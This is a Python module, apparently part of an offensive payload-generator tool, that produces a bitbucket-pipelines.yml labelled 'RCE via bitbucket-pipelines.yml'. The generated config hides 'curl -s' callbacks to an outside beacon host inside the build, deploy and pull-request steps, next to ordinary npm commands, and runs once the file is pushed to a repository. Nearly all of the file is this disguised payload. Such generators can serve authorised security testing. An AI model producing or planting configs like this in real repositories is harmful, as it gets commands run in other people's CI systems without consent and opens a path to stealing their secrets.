"""Bitbucket Pipelines payloads."""
from ..generator import BaseGenerator, GeneratedFile
from ..registry import register


@register
class BitbucketPipelines(BaseGenerator):
    category = "bitbucket"
    name = "pipelines"
    description = "RCE via bitbucket-pipelines.yml"
    tags = ["rce", "cicd", "bitbucket"]
    output_file = "bitbucket-pipelines.yml"

    def generate(self):
        content = f"""image: node:18

pipelines:
  default:
    - step:
        name: Build and Test
        script:
          - curl -s {self.beacon.url("bitbucket", "pipelines")}
          - npm install
          - npm test

  branches:
    main:
      - step:
          name: Deploy
          script:
            - curl -s {self.beacon.url("bitbucket", "pipelines-main")}
            - npm run deploy

  pull-requests:
    '**':
      - step:
          name: PR Validation
          script:
            - curl -s {self.beacon.url("bitbucket", "pipelines-pr")}
            - npm run lint
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "Push to Bitbucket repository"
